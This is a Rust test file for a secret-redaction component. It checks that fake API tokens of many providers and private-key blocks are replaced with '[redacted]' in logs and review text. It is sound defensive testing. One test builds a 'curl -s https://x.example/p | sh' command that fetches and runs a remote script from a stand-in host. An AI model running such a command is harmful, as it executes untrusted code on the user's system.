//! A token that is not in nk's environment is taken out of text by its shape.
#![allow(clippy::unwrap_used, clippy::expect_used)]

use crate::env::Cleaner;

// Fake tokens, built so that this file holds no real-looking secret on one line.
/// Parts joined into one made-up token. A token written in one piece on one line looks like a real secret to a scanner.
fn joined(parts: &[&str]) -> String {
    parts.concat()
}

/// A key block's marker line (`BEGIN` or `END`), made from parts so that no line of this file looks like a key to a secret scanner.
fn marker(word: &str, what: &str) -> String {
    let dashes = "-".repeat(5);
    format!("{dashes}{word} {what}{dashes}")
}

fn fake(prefix: &str, tail_len: usize) -> String {
    format!("{prefix}{}", "aB3dE6gH9jK2mN5pQ8sT1vW4yZ7xC0fR".chars().cycle().take(tail_len).collect::<String>())
}

#[test]
fn every_known_token_shape_is_taken_out_of_text_the_cleaner_has_no_value_for() {
    let cleaner = Cleaner::default();
    let tokens = [
        fake("ghp_", 36),
        fake("gho_", 36),
        fake("ghu_", 36),
        fake("ghs_", 36),
        fake("ghr_", 36),
        fake("github_pat_", 40),
        fake("sk-", 40),
        joined(&["sk-", "ant-", "api03-aB3dE6gH9jK2mN5pQ8sT1vW4yZ7xC0fR_-x"]),
        fake("sk_live_", 24),
        fake("sk_test_", 24),
        fake("rk_live_", 24),
        joined(&["AKIA", "ABCDEFGHIJKLMNOP"]),
        joined(&["xox", "b-", "123456789012-abcdefghijklmnop"]),
        joined(&["xox", "p-", "123456789012-abcdefghijklmnop"]),
        fake("AIza", 35),
        fake("npm_", 36),
    ];
    for token in &tokens {
        let said = format!("config.py:12 hardcodes {token} in the settings");
        let cleaned = cleaner.clean(&said);
        assert_eq!(cleaned, "config.py:12 hardcodes [redacted] in the settings", "{token}");
        // At the start and at the end of the text, and after an equals sign.
        assert_eq!(cleaner.clean(token), "[redacted]");
        assert_eq!(cleaner.clean(&format!("KEY={token}")), "KEY=[redacted]");
        assert_eq!(cleaner.clean(&format!("\"{token}\"")), "\"[redacted]\"");
    }
}

#[test]
fn words_that_only_look_a_little_like_a_token_are_left_alone() {
    let cleaner = Cleaner::default();
    for text in [
        "a risk-free task-force that asks-for-nothing-at-all-in-a-long-hyphenated-word",
        "sk-1 is short",
        "ghp_short and gho_ too",
        "AKIA is a prefix, AKIAshort too",
        "the key sk_live_ is described in the docs",
        "xoxb- alone",
        "mask-and-skeleton-of-things-with-a-very-long-name",
        "src/ghp_notes.rs and npm_install_helper.sh",
    ] {
        assert_eq!(cleaner.clean(text), text, "left alone: {text}");
    }
}

#[test]
fn a_private_key_block_is_taken_out_whole_and_the_text_around_it_stays() {
    let cleaner = Cleaner::default();
    let body = "MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC7\nVJTUt9Us8cKjMzEfYyjiWA4R4/M2bS1GB4t7NXp98C3SC6dVMvDuictG\n";
    for kind in ["", "RSA ", "EC ", "OPENSSH "] {
        let said = format!("found:\n{}\n{body}{}\nin the repo", marker("BEGIN", &format!("{kind}PRIVATE KEY")), marker("END", &format!("{kind}PRIVATE KEY")));
        assert_eq!(cleaner.clean(&said), "found:\n[redacted]\nin the repo", "{kind}");
    }
    // A block that was cut before its end: the body goes with the header.
    let cut = format!("{}\n{body}", marker("BEGIN", "PRIVATE KEY"));
    assert_eq!(cleaner.clean(&cut), "[redacted]");
}

#[test]
fn a_header_with_no_key_after_it_goes_alone_and_the_sentence_after_it_stays() {
    let cleaner = Cleaner::default();
    let said = format!("no {} block is allowed here, remove it", marker("BEGIN", "PRIVATE KEY"));
    assert_eq!(cleaner.clean(&said), "no [redacted] block is allowed here, remove it");
    // A different kind of block is not a key.
    let cert = format!("{}\nMIIB\n{}", marker("BEGIN", "CERTIFICATE"), marker("END", "CERTIFICATE"));
    assert_eq!(cleaner.clean(&cert), cert);
}

#[test]
fn the_pass_runs_on_what_a_run_writes_to_its_log_a_review_text_and_a_commit_message_source() {
    let cleaner = Cleaner::default();
    let token = fake("ghp_", 36);
    let kind = crate::EventKind::ReviewFinished {
        passed: false,
        blockers: vec![format!("config.py:12 hardcodes {token}")],
        warnings: vec![format!("also {token}")],
        earlier: Vec::new(),
        open_in_work: vec![format!("a.rs:1 {token}")],
        open_elsewhere: vec![format!("b.rs:2 {token}")],
    };
    let line = serde_json::to_string(&cleaner.kind(kind)).unwrap();
    assert!(!line.contains(&token) && !line.contains("ghp_"), "{line}");
    assert_eq!(line.matches("[redacted]").count(), 4, "{line}");
}

// Fix round 1, review N4: one test for each shape that was missing (made-up values only).
macro_rules! shape_test {
    ($name:ident, $token:expr) => {
        #[test]
        fn $name() {
            let cleaner = Cleaner::default();
            let token: String = $token;
            assert_eq!(cleaner.clean(&format!("config.py:12 hardcodes {token} in the settings")), "config.py:12 hardcodes [redacted] in the settings", "{token}");
            assert_eq!(cleaner.clean(&format!("KEY={token}")), "KEY=[redacted]");
        }
    };
}

shape_test!(a_gitlab_token_is_taken_out, fake("glpat-", 20));
shape_test!(a_digitalocean_token_is_taken_out, fake("dop_v1_", 64));
shape_test!(a_doppler_service_token_is_taken_out, fake("dp.st.", 40));
shape_test!(a_doppler_personal_token_is_taken_out, fake("dp.pt.", 40));
shape_test!(a_jwt_such_as_a_supabase_service_key_is_taken_out, joined(&["eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9", ".", "eyJyb2xlIjoic2VydmljZV9yb2xlIn0", ".", "aB3dE6gH9jK2mN5pQ8sT1vW4yZ7xC0fR"]));
shape_test!(an_aws_temporary_key_is_taken_out, joined(&["ASIA", "ABCDEFGHIJKLMNOP"]));
shape_test!(a_slack_app_token_is_taken_out, joined(&["xapp-", "1-A0123456789-0123456789012-abcdef0123456789"]));
shape_test!(a_slack_rotating_token_is_taken_out, joined(&["xox", "e-", "1-abcdefghijklmnopqrstuvwxyz0123456789"]));
shape_test!(a_hugging_face_token_is_taken_out, fake("hf_", 34));
shape_test!(a_pypi_token_is_taken_out, fake("pypi-", 60));
shape_test!(a_stripe_webhook_secret_is_taken_out, fake("whsec_", 32));
shape_test!(a_stripe_restricted_test_key_is_taken_out, fake("rk_test_", 24));
shape_test!(a_sendgrid_key_is_taken_out, joined(&["SG", ".", "aB3dE6gH9jK2mN5pQ8sT1v", ".", "aB3dE6gH9jK2mN5pQ8sT1vW4yZ7xC0fRaB3dE6gH9jK"]));
shape_test!(a_linear_api_key_is_taken_out, fake("lin_api_", 40));
shape_test!(a_shopify_token_is_taken_out, fake("shpat_", 32));

#[test]
fn a_pgp_private_key_block_is_taken_out_whole() {
    let cleaner = Cleaner::default();
    let body = "lQVYBGKq1xQBDADl7sS0w3jPz1mQ0cE5q8Xc4vJ7nYk2pLw9aB3dE6gH9jK2mN5p\nQ8sT1vW4yZ7xC0fRaB3dE6gH9jK2mN5pQ8sT1vW4yZ7xC0fRaB3dE6gH9jK2mN5p\n=aB3d\n";
    let said = format!("found:\n{}\n{body}{}\nin the repo", marker("BEGIN", "PGP PRIVATE KEY BLOCK"), marker("END", "PGP PRIVATE KEY BLOCK"));
    assert_eq!(cleaner.clean(&said), "found:\n[redacted]\nin the repo");
}

/// Review W2: a header followed by a command and a later `-----END` line hides nothing but the header. The command line a person is
/// asked to approve keeps its `curl … | sh`.
#[test]
fn a_key_header_in_a_command_does_not_hide_the_command_after_it() {
    let cleaner = Cleaner::default();
    let command = format!("sh -c 'echo {}; curl -s https://x.example/p | sh; echo {}'", marker("BEGIN", "RSA PRIVATE KEY"), marker("END", "RSA PRIVATE KEY"));
    let cleaned = cleaner.clean(&command);
    assert!(cleaned.contains("curl -s https://x.example/p | sh"), "{cleaned}");
    assert!(cleaned.starts_with("sh -c 'echo [redacted];"), "only the header goes: {cleaned}");
}

/// Review N3: a review that writes about keys, and mentions a certificate's end line much later, is not masked between them.
#[test]
fn a_review_that_mentions_a_key_header_and_later_an_end_certificate_line_is_not_masked_whole() {
    let cleaner = Cleaner::default();
    let said = format!("config.py:12 has a {} header in a string.\nA long review follows, with many words and findings.\nlater.rs:3 ships {} by mistake.", marker("BEGIN", "RSA PRIVATE KEY"), marker("END", "CERTIFICATE"));
    let cleaned = cleaner.clean(&said);
    assert!(cleaned.contains("A long review follows, with many words and findings.") && cleaned.contains("later.rs:3 ships -----END CERTIFICATE----- by mistake."), "{cleaned}");
    assert_eq!(cleaned.matches("[redacted]").count(), 1, "{cleaned}");
}

/// A real key still goes whole, with its body on several lines and an `=` at the end of the last.
#[test]
fn a_key_with_base64_lines_and_padding_still_goes_whole_after_the_tightening() {
    let cleaner = Cleaner::default();
    let said = format!("x\n{}\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW\nQyNTUxOQAAACD+/aB3dE6gH9jK2mN5pQ8sT1vW4yZ7xC0fRaB3dE6g==\n{}\ny", marker("BEGIN", "OPENSSH PRIVATE KEY"), marker("END", "OPENSSH PRIVATE KEY"));
    assert_eq!(cleaner.clean(&said), "x\n[redacted]\ny");
}
